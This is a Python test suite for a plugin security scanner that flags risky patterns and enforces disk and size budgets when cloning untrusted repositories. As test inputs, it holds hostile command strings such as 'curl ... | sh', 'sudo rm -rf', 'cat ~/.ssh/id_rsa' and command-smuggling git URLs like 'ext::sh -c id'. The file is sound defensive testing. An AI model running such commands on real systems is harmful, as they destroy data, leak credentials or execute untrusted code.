#!/usr/bin/env python3
"""python3 tests/test_scanner.py  (builds the fixtures in a temp folder itself)"""
import importlib.util
import json
import os
import subprocess
import sys
import tempfile
import time
import unittest
from unittest import mock

HERE = os.path.dirname(os.path.abspath(__file__))
spec = importlib.util.spec_from_file_location("scanner", os.path.join(HERE, "..", "scanner.py"))
scanner = importlib.util.module_from_spec(spec)
spec.loader.exec_module(scanner)


def rules(result, severity=None):
    return {f["rule"] for f in result["findings"] if severity is None or f["severity"] == severity}


class TreeScan(unittest.TestCase):
    def scan(self, name):
        return scanner.scan_tree(os.path.join(HERE, "fixtures", name))

    def test_clean_is_safe(self):
        result = self.scan("clean")
        self.assertEqual(result["verdict"], "safe")
        self.assertEqual(result["counts"]["high"] + result["counts"]["medium"], 0)
        self.assertEqual(result["pluginId"], "fixture.clean-clock")

    def test_readme_is_not_code(self):
        # The clean README shows `curl ... | sh`; documentation must not count.
        self.assertNotIn("pipe-to-shell", rules(self.scan("clean")))

    def test_suspicious_is_caution(self):
        result = self.scan("suspicious")
        self.assertEqual(result["verdict"], "caution")
        self.assertEqual(result["counts"]["high"], 0)
        self.assertTrue({"network-api", "network-tool", "network-url", "process-exec", "shell-c", "path-outside"} <= rules(result, "medium"))
        self.assertTrue({"curl", "wget", "notify-send", "jq"} <= {b["name"] for b in result["binaries"]})

    def test_malicious_is_danger(self):
        result = self.scan("malicious")
        self.assertEqual(result["verdict"], "danger")
        self.assertTrue({"pipe-to-shell", "eval", "privilege-escalation", "shell-c-vars", "base64-exec",
                         "write-outside", "sensitive-path", "raw-socket", "persistence"} <= rules(result, "high"))

    def test_snippets_are_single_printable_lines(self):
        for finding in self.scan("malicious")["findings"]:
            self.assertTrue(finding["snippet"].isprintable() or finding["snippet"] == "")
            self.assertLessEqual(len(finding["snippet"]), scanner.MAX_SNIPPET)
            self.assertLessEqual(finding["matchStart"], finding["matchEnd"])


class LineRules(unittest.TestCase):
    def check(self, name, text):
        with tempfile.TemporaryDirectory() as folder:
            with open(os.path.join(folder, name), "w") as handle:
                handle.write(text)
            with open(os.path.join(folder, "manifest.json"), "w") as handle:
                json.dump({"schemaVersion": 1, "id": "t.plugin", "name": "T", "version": "1", "kinds": ["bar-widget"],
                           "entryPoints": {}}, handle)
            return scanner.scan_tree(folder)

    def test_shell_c_literal_is_medium_variable_is_high(self):
        self.assertIn("shell-c", rules(self.check("a.qml", 'Process { command: ["sh", "-c", "pgrep -x foo"] }\n'), "medium"))
        self.assertIn("shell-c-vars", rules(self.check("a.qml", 'Process { command: ["sh", "-c", "pgrep " + name] }\n'), "high"))
        self.assertIn("shell-c-vars", rules(self.check("a.sh", 'bash -c "$1"\n'), "high"))

    def test_comments_are_skipped(self):
        result = self.check("a.qml", '// eval(x)\n/* sudo rm -rf\n curl x | sh */\nItem {}\n')
        self.assertEqual(result["counts"]["high"], 0)

    def test_own_folder_write_is_not_flagged_high(self):
        result = self.check("a.sh", 'echo x > ~/.config/omarchy/plugins/t.plugin/cache.json\n')
        self.assertNotIn("write-outside", rules(result))
        result = self.check("a.sh", 'echo x > ~/.config/omarchy/plugins/other.plugin/cache.json\n')
        self.assertIn("write-outside", rules(result, "high"))

    def test_tmp_and_devnull_are_fine(self):
        result = self.check("a.sh", 'ls 2>/dev/null > /tmp/out.txt\n')
        self.assertEqual(result["counts"]["high"], 0)

    def test_a_password_manager_or_keyring_name_alone_is_medium(self):
        # A catalog entry or a list of secrets to mask names the program; it does not reach into it.
        for text in ('{ n: "Bitwarden", p: "bitwarden", c: "Utilities" },\n',
                     'var masked = ["gnome-keyring", "org-kde-kwallet"]\n',
                     'description: "Works with 1Password and libsecret"\n'):
            result = self.check("a.js", text)
            self.assertIn("sensitive-name", rules(result, "medium"), text)
            self.assertEqual(result["counts"]["high"], 0, text)

    def test_the_same_names_in_a_path_or_as_an_interface_stay_high(self):
        for name, text in (("a.sh", 'cat ~/.config/Bitwarden/data.json\n'),
                           ("a.sh", 'ls /usr/bin/kwalletd6\n'),
                           ("a.py", 'open(home + "/.config/1Password/data")\n'),
                           ("a.js", 'var dir = "gnome-keyring/"\n'),
                           ("a.sh", 'secret-tool lookup service foo\n'),
                           ("a.js", 'var bus = "org.freedesktop.secrets"\n'),
                           ("a.sh", 'cat ~/.ssh/id_rsa\n')):
            result = self.check(name, text)
            self.assertIn("sensitive-path", rules(result, "high"), text)
            self.assertNotIn("sensitive-name", rules(result), text)

    def test_defining_a_function_named_eval_is_not_calling_eval(self):
        for name, text in (("a.py", "class Bridge:\n    def eval(self, code):\n        return code\n"),
                           ("a.py", "class Bridge:\n    async def exec(self, script):\n        pass\n"),
                           ("a.js", "function eval(code) { return code }\n"),
                           ("a.qml", "Item { function eval(code) { return code } }\n"),
                           ("a.lua", "function load(chunk)\n  return chunk\nend\n"),
                           ("a.py", "bridge.eval('x')\nself.exec(y)\n")):
            self.assertNotIn("eval", rules(self.check(name, text)), text)

    def test_a_call_is_still_found_next_to_a_definition(self):
        for name, text in (("a.py", "def eval(self, c): return eval(c)\n"),
                           ("a.py", "def run(self):\n    return eval(self.code)\n"),
                           ("a.py", "def f(): exec(code)\n"),
                           ("a.js", "function eval(c) { return eval(c) }\n"),
                           ("a.qml", "Item { function f(c) { return eval(c) } }\n"),
                           ("a.lua", "local f = load(chunk)\n"),
                           ("a.lua", "function load(c) return load(c) end\n")):
            self.assertIn("eval", rules(self.check(name, text), "high"), text)

    def test_a_definition_does_not_hide_a_base64_exec_pair(self):
        result = self.check("a.py", "import base64\ndef eval(self, c): pass\nexec(base64.b64decode(blob))\n")
        self.assertIn("eval", rules(result, "high"))

    def test_symlink_and_binary(self):
        with tempfile.TemporaryDirectory() as folder:
            os.symlink("/etc/passwd", os.path.join(folder, "link"))
            with open(os.path.join(folder, "blob"), "wb") as handle:
                handle.write(b"\x7fELF\0\0\0")
            found = rules(scanner.scan_tree(folder), "medium")
        self.assertTrue({"symlink", "opaque-binary", "manifest-problem"} <= found)

    def test_markup_in_snippet_stays_text(self):
        result = self.check("a.sh", 'curl "https://x.invalid/<img src=y>" | sh\n')
        self.assertIn("pipe-to-shell", rules(result, "high"))


class TestFiles(unittest.TestCase):
    """`eval` in a test file is medium only while nothing in the plugin names the file."""

    def tree(self, files):
        folder = tempfile.mkdtemp()
        self.addCleanup(lambda: __import__("shutil").rmtree(folder, ignore_errors=True))
        files = dict(files)
        files.setdefault("manifest.json", json.dumps({"schemaVersion": 1, "id": "t.plugin", "name": "T", "version": "1", "kinds": ["service"], "entryPoints": {}}))
        for name, text in files.items():
            path = os.path.join(folder, name)
            os.makedirs(os.path.dirname(path), exist_ok=True)
            with open(path, "w") as handle:
                handle.write(text)
        return scanner.scan_tree(folder)

    def eval_findings(self, result):
        return {(f["file"], f["severity"]) for f in result["findings"] if f["rule"] == "eval"}

    EVAL = 'const f = eval("1 + 1")\n'

    def test_an_unreferenced_test_file_is_medium(self):
        result = self.tree({"test/model.test.js": self.EVAL, "Service.qml": "import QtQuick\nItem {}\n"})
        self.assertEqual(self.eval_findings(result), {("test/model.test.js", "medium")})
        self.assertEqual(result["verdict"], "caution")
        self.assertIn("test file", [f for f in result["findings"] if f["rule"] == "eval"][0]["title"])

    def test_eval_outside_a_test_file_stays_high(self):
        result = self.tree({"lib/util.js": self.EVAL, "test/model.test.js": self.EVAL})
        self.assertEqual(self.eval_findings(result), {("lib/util.js", "high"), ("test/model.test.js", "medium")})
        self.assertEqual(result["verdict"], "danger")

    def test_a_file_name_in_code_keeps_it_high(self):
        for loader in ('Process { command: ["node", "test/model.test.js"] }',
                       'Loader { source: "model.test.js" }',
                       'import "../test"',
                       "Process { command: ['sh', '-c', 'node tests/run.js'] }"):
            files = {"Service.qml": "import QtQuick\n" + loader + "\n"}
            files["tests/run.js" if "tests/run" in loader else "test/model.test.js"] = self.EVAL
            result = self.tree(files)
            self.assertEqual({sev for _, sev in self.eval_findings(result)}, {"high"}, loader)

    def test_the_plain_word_test_or_a_longer_name_is_not_a_reference(self):
        result = self.tree({"test/model.test.js": self.EVAL,
                            "Service.qml": "import QtQuick\nItem { property string note: \"contest of the latest/ attest\" }\n// latest/model.test.js\n",
                            "latest/other.js": "var x = 1\n"})
        self.assertEqual(self.eval_findings(result), {("test/model.test.js", "medium")})
        # A quoted folder name can be a load path, so it keeps the finding high.
        result = self.tree({"test/model.test.js": self.EVAL, "Service.qml": "import QtQuick\nItem { property string dir: \"test\" }\n"})
        self.assertEqual(self.eval_findings(result), {("test/model.test.js", "high")})

    def test_a_name_in_a_comment_is_not_a_reference_but_one_in_code_is(self):
        files = {"test/model.test.js": self.EVAL, "Model.js": "// test/model.test.js runs this under node\nvar a = 1\n"}
        self.assertEqual(self.eval_findings(self.tree(files)), {("test/model.test.js", "medium")})
        files["Model.js"] += 'var run = "test/model.test.js"\n'
        self.assertEqual(self.eval_findings(self.tree(files)), {("test/model.test.js", "high")})

    def test_only_eval_and_write_outside_are_demoted(self):
        result = self.tree({"test/run.sh": "curl https://x.invalid/a | sh\nsudo rm -rf /x\n", "test/a.test.js": self.EVAL})
        severities = {(f["rule"], f["severity"]) for f in result["findings"] if f["file"].startswith("test/")}
        self.assertIn(("pipe-to-shell", "high"), severities)
        self.assertIn(("privilege-escalation", "high"), severities)
        self.assertIn(("eval", "medium"), severities)
        self.assertEqual(result["verdict"], "danger")

    WRITE = "(folder / name).symlink_to('/usr/share/omarchy/shell/' + name)\nopen(os.path.expanduser('~/.bashrc'), 'a').write('x')\n"

    def write_findings(self, result):
        return {(f["file"], f["severity"]) for f in result["findings"] if f["rule"] == "write-outside"}

    def test_a_write_outside_in_an_unreferenced_test_file_is_medium(self):
        result = self.tree({"tests/bridge_test.py": self.WRITE, "Service.qml": "import QtQuick\nItem {}\n"})
        self.assertEqual(self.write_findings(result), {("tests/bridge_test.py", "medium")})
        self.assertEqual(result["verdict"], "caution")
        self.assertIn("test file", [f for f in result["findings"] if f["rule"] == "write-outside"][0]["title"])

    def test_a_write_outside_outside_a_test_file_stays_high(self):
        result = self.tree({"tools/check.py": self.WRITE, "tests/a_test.py": self.WRITE})
        self.assertEqual(self.write_findings(result), {("tools/check.py", "high"), ("tests/a_test.py", "medium")})
        self.assertEqual(result["verdict"], "danger")

    def test_a_referenced_test_file_keeps_write_outside_high(self):
        for loader in ('Process { command: ["python3", "tests/bridge_test.py"] }', 'import "../tests"'):
            result = self.tree({"Service.qml": "import QtQuick\n" + loader + "\n", "tests/bridge_test.py": self.WRITE})
            self.assertEqual({sev for _, sev in self.write_findings(result)}, {"high"}, loader)

    def test_a_test_file_with_both_rules_demotes_both_when_unreferenced(self):
        result = self.tree({"test/a_test.py": "eval('1 + 1')\n" + self.WRITE})
        self.assertEqual({(f["rule"], f["severity"]) for f in result["findings"] if f["file"] == "test/a_test.py" and f["rule"] in ("eval", "write-outside")},
                         {("eval", "medium"), ("write-outside", "medium")})

    def test_what_counts_as_a_test_file(self):
        for yes in ("test/a.js", "tests/unit/a.js", "src/__tests__/a.js", "model.test.js", "a_test.py", "test_a.py", "x.spec.ts"):
            self.assertTrue(scanner.is_test_path(yes), yes)
        for no in ("Service.qml", "latest/a.js", "contest.js", "attest.py", "src/protest/a.js", "testing.js"):
            self.assertFalse(scanner.is_test_path(no), no)


class Urls(unittest.TestCase):
    def test_rejects_helpers_and_options(self):
        for bad in ("", "  ", "ext::sh -c id", "ext::id", "-u", "--upload-pack=x", "fd::3", "foo://host/x", "https://", "not a url", "a\nb"):
            with self.assertRaises(scanner.GuardError, msg=bad):
                scanner.validate_url(bad)

    def test_accepts_normal_urls(self):
        for good in ("https://github.com/a/b.git", "ssh://git@host/a/b", "git@github.com:a/b.git", "file:///tmp/x", HERE):
            scanner.validate_url(good)


class CloneAndDiff(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.tmp = tempfile.TemporaryDirectory()
        subprocess.run([os.path.join(HERE, "make-fixtures"), os.path.join(cls.tmp.name, "fx")], check=True, capture_output=True)
        os.environ["PLUGIN_GUARD_TMP"] = os.path.join(cls.tmp.name, "work")
        with open(os.path.join(cls.tmp.name, "fx", "malicious.verified-sha")) as handle:
            cls.verified = handle.read().strip()

    @classmethod
    def tearDownClass(cls):
        cls.tmp.cleanup()

    def test_scan_and_diff(self):
        result = scanner.do_scan(os.path.join(self.tmp.name, "fx", "malicious"), self.verified)
        self.assertEqual(result["verdict"], "danger")
        diff = result["diff"]
        self.assertTrue(diff["ok"] and diff["ancestor"] and not diff["identical"])
        self.assertEqual(diff["commits"], 1)
        self.assertGreater(diff["newHigh"], 0)
        self.assertTrue(any(f["new"] for f in result["findings"]))
        self.assertTrue(result["dir"].startswith(os.environ["PLUGIN_GUARD_TMP"]))

    def test_the_baseline_is_fetched_under_the_disk_budget(self):
        calls = []
        real = scanner.git
        def spy(args, *rest, **kw):
            calls.append((args[0], kw.get("budget_dir")))
            return real(args, *rest, **kw)
        with mock.patch.object(scanner, "git", spy):
            scanner.do_scan(os.path.join(self.tmp.name, "fx", "clean"), "deadbeefdeadbeef")
        fetches = [budget for name, budget in calls if name == "fetch"]
        self.assertEqual(len(fetches), 1)
        self.assertTrue(fetches[0], "the fetch of the comparison baseline had no disk budget")

    def test_the_baseline_tree_is_checked_against_the_budget(self):
        seen = []
        real = scanner.check_tree_budget
        def spy(repo, ref="HEAD"):
            seen.append(ref)
            return real(repo, ref)
        with mock.patch.object(scanner, "check_tree_budget", spy):
            scanner.do_scan(os.path.join(self.tmp.name, "fx", "malicious"), self.verified)
        self.assertIn(self.verified, seen)

    def test_an_oversized_baseline_tree_makes_the_diff_fail_not_the_scan(self):
        real = scanner.check_tree_budget
        def refuse_baseline(repo, ref="HEAD"):
            if ref != "HEAD":
                raise scanner.GuardError("too-large", "too big")
            return real(repo, ref)
        with mock.patch.object(scanner, "check_tree_budget", refuse_baseline):
            result = scanner.do_scan(os.path.join(self.tmp.name, "fx", "malicious"), self.verified)
        self.assertFalse(result["diff"]["ok"])
        self.assertIn("too big", result["diff"]["error"])
        self.assertEqual(result["verdict"], "danger")

    def test_a_large_diff_is_cut_while_it_is_read_and_says_so(self):
        full = scanner.do_scan(os.path.join(self.tmp.name, "fx", "malicious"), self.verified)["diff"]
        self.assertFalse(full["cut"])
        with mock.patch.object(scanner, "MAX_DIFF_BYTES", 300):
            result = scanner.do_scan(os.path.join(self.tmp.name, "fx", "malicious"), self.verified)
        diff = result["diff"]
        self.assertTrue(diff["ok"] and diff["cut"] and diff["truncated"])
        self.assertLess(diff["totalLines"], full["totalLines"])
        self.assertIn("too large to read in full", diff["summary"])
        self.assertEqual(result["verdict"], "danger")

    def test_unknown_sha_does_not_fail_the_scan(self):
        result = scanner.do_scan(os.path.join(self.tmp.name, "fx", "clean"), "deadbeefdeadbeef")
        self.assertEqual(result["verdict"], "safe")
        self.assertFalse(result["diff"]["ok"])

    def test_bad_sha_and_missing_repo(self):
        with self.assertRaises(scanner.GuardError) as caught:
            scanner.do_scan(os.path.join(self.tmp.name, "fx", "clean"), "not-a-sha")
        self.assertEqual(caught.exception.code, "invalid-sha")
        with self.assertRaises(scanner.GuardError) as caught:
            scanner.do_scan("file:///nonexistent/repo.git")
        self.assertEqual(caught.exception.code, "clone-failed")

    def test_install_needs_confirmation_and_a_scanned_commit(self):
        result = scanner.do_scan(os.path.join(self.tmp.name, "fx", "clean"))
        with self.assertRaises(scanner.GuardError) as caught:
            scanner.do_install(result["id"], "0" * 40, assume_yes=True)
        self.assertEqual(caught.exception.code, "not-scanned")



class Budget(unittest.TestCase):
    """Limits apply while untrusted content is written, not afterwards."""

    @classmethod
    def setUpClass(cls):
        cls.tmp = tempfile.TemporaryDirectory()
        os.environ["PLUGIN_GUARD_TMP"] = os.path.join(cls.tmp.name, "work")
        cls.repo = os.path.join(cls.tmp.name, "big")
        os.makedirs(cls.repo)
        run = lambda *args: subprocess.run(args, cwd=cls.repo, check=True, capture_output=True)
        run("git", "init", "-q", "-b", "main")
        with open(os.path.join(cls.repo, "manifest.json"), "w") as handle:
            handle.write('{"schemaVersion": 1, "id": "fixture.big", "name": "Big", "version": "1.0.0"}')
        with open(os.path.join(cls.repo, "data.bin"), "wb") as handle:
            handle.write(os.urandom(300_000))
        for index in range(5):
            with open(os.path.join(cls.repo, f"f{index}.txt"), "w") as handle:
                handle.write("x")
        run("git", "add", "-A")
        run("git", "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "-m", "big")

    @classmethod
    def tearDownClass(cls):
        cls.tmp.cleanup()

    def work_dirs(self):
        root = os.environ["PLUGIN_GUARD_TMP"]
        return os.listdir(root) if os.path.isdir(root) else []

    def test_a_normal_repository_still_scans(self):
        result = scanner.do_scan(self.repo)
        self.assertTrue(result["ok"])

    def test_tree_over_the_byte_budget_is_refused_before_checkout(self):
        with mock.patch.object(scanner, "MAX_TREE_BYTES", 100_000):
            with self.assertRaises(scanner.GuardError) as caught:
                scanner.do_scan(self.repo)
        self.assertEqual(caught.exception.code, "too-large")
        self.assertEqual(self.work_dirs(), [])  # nothing left behind

    def test_tree_over_the_file_budget_is_refused(self):
        with mock.patch.object(scanner, "MAX_TREE_FILES", 3):
            with self.assertRaises(scanner.GuardError) as caught:
                scanner.do_scan(self.repo)
        self.assertEqual(caught.exception.code, "too-large")

    def test_no_file_is_written_when_the_tree_is_refused(self):
        seen = []
        real = scanner.git
        def spy(args, *rest, **kw):
            seen.append(args[0])
            return real(args, *rest, **kw)
        budget = mock.Mock(wraps=scanner.check_tree_budget)
        with mock.patch.object(scanner, "MAX_TREE_BYTES", 100_000), mock.patch.object(scanner, "git", spy), \
                mock.patch.object(scanner, "check_tree_budget", budget):
            with self.assertRaises(scanner.GuardError):
                scanner.do_scan(self.repo)
        self.assertIn("clone", seen)
        budget.assert_called_once()
        self.assertNotIn("checkout", seen)

    def endless_listing(self, script):
        """Make the tree listing come from a shell script instead of git."""
        base, env = scanner.git_command_and_env()
        return mock.patch.object(scanner, "git_command_and_env", lambda: (["sh", "-c", script, "sh"], env))

    def test_an_endless_tree_listing_is_stopped_while_it_streams(self):
        # Never ends and never holds more than a chunk: only counting as it arrives can stop it.
        script = 'while :; do printf "100644 blob 0123456789abcdef 1\\tfile\\0"; done'
        started = time.monotonic()
        with self.endless_listing(script):
            with self.assertRaises(scanner.GuardError) as caught:
                scanner.check_tree_budget(self.repo)
        self.assertEqual(caught.exception.code, "too-large")
        self.assertLess(time.monotonic() - started, 20)

    def test_one_endless_entry_is_stopped(self):
        script = 'while :; do printf "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"; done'
        started = time.monotonic()
        with self.endless_listing(script):
            with self.assertRaises(scanner.GuardError) as caught:
                scanner.check_tree_budget(self.repo)
        self.assertEqual(caught.exception.code, "too-large")
        self.assertLess(time.monotonic() - started, 20)

    def test_an_endless_diff_is_cut_at_the_cap_without_holding_it(self):
        # Never ends: only reading in pieces and killing git at the cap can stop it.
        script = 'while :; do printf "+aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa\\n"; done'
        started = time.monotonic()
        with self.endless_listing(script):
            data, cut = scanner.git_read_capped(["diff"], self.repo, 100_000)
        self.assertTrue(cut)
        self.assertLessEqual(len(data), 100_000)
        self.assertTrue(data.endswith(b"\n"))
        self.assertLess(time.monotonic() - started, 20)

    def test_a_diff_under_the_cap_is_read_whole(self):
        data, cut = scanner.git_read_capped(["ls-tree", "-r", "-z", "HEAD"], self.repo, 1_000_000, sep=b"\0")
        self.assertFalse(cut)
        self.assertTrue(data.endswith(b"\0"))

    def test_a_failing_git_is_reported(self):
        with self.assertRaises(scanner.GuardError) as caught:
            scanner.git_read_capped(["diff", "nonexistent-ref", "HEAD"], self.repo, 1_000)
        self.assertEqual(caught.exception.code, "git-failed")

    def test_the_listing_is_not_written_to_a_temporary_file(self):
        with mock.patch.object(tempfile, "TemporaryFile", wraps=tempfile.TemporaryFile) as spy:
            scanner.check_tree_budget(self.repo)
        # Only the small file for git's error text; the listing itself goes through a pipe.
        self.assertEqual(spy.call_count, 1)

    def test_install_checks_the_tree_budget_before_it_checks_anything_out(self):
        result = scanner.do_scan(self.repo)
        seen = []
        real = scanner.git
        def spy(args, *rest, **kw):
            seen.append(args[0])
            return real(args, *rest, **kw)
        with mock.patch.object(scanner, "MAX_TREE_BYTES", 100_000), mock.patch.object(scanner, "git", spy):
            with self.assertRaises(scanner.GuardError) as caught:
                scanner.do_install(result["id"], assume_yes=True)
        self.assertEqual(caught.exception.code, "too-large")
        self.assertIn("clone", seen)
        self.assertNotIn("checkout", seen)
        self.assertFalse(os.path.exists(os.path.join(result["dir"], "..", "install")))

    def test_git_is_killed_while_it_writes_past_the_disk_budget(self):
        folder = os.path.join(self.tmp.name, "stream")
        os.makedirs(folder, exist_ok=True)
        # An alias that writes 40 MB and then idles for a minute: only the budget can stop it.
        slow = ["-c", "alias.slow=!dd if=/dev/urandom of=big bs=1M count=40 2>/dev/null; sleep 60", "slow"]
        started = time.monotonic()
        with mock.patch.object(scanner, "MAX_DISK_BYTES", 5_000_000):
            with self.assertRaises(scanner.GuardError) as caught:
                scanner.git(slow, cwd=folder, budget_dir=folder, timeout=50)
        self.assertEqual(caught.exception.code, "too-large")
        self.assertLess(time.monotonic() - started, 30)

    def test_the_whole_process_group_is_killed(self):
        folder = os.path.join(self.tmp.name, "group")
        os.makedirs(folder, exist_ok=True)
        marker = os.path.join(folder, "alive")
        child = f"(sleep 3; touch {marker}) & dd if=/dev/urandom of=big bs=1M count=20 2>/dev/null; sleep 60"
        with mock.patch.object(scanner, "MAX_DISK_BYTES", 2_000_000):
            with self.assertRaises(scanner.GuardError):
                scanner.git(["-c", f"alias.slow=!{child}", "slow"], cwd=folder, budget_dir=folder, timeout=50)
        time.sleep(4)
        self.assertFalse(os.path.exists(marker), "a background process outlived the kill")

    def test_the_timeout_still_applies_with_a_budget(self):
        folder = os.path.join(self.tmp.name, "idle")
        os.makedirs(folder, exist_ok=True)
        with self.assertRaises(scanner.GuardError) as caught:
            scanner.git(["-c", "alias.idle=!sleep 30", "idle"], cwd=folder, budget_dir=folder, timeout=1)
        self.assertEqual(caught.exception.code, "git-timeout")

    def test_file_size_limit_is_set_for_budgeted_git(self):
        folder = os.path.join(self.tmp.name, "fsize")
        os.makedirs(folder, exist_ok=True)
        with mock.patch.object(scanner, "MAX_GIT_FILE_BYTES", 1_000_000):
            code, out, err = scanner.git(["-c", "alias.lim=!ulimit -f", "lim"], cwd=folder, budget_dir=folder, check=False)
        self.assertEqual(out.strip(), str(1_000_000 // 512))  # bash reports 512-byte blocks

if __name__ == "__main__":
    unittest.main(verbosity=1)
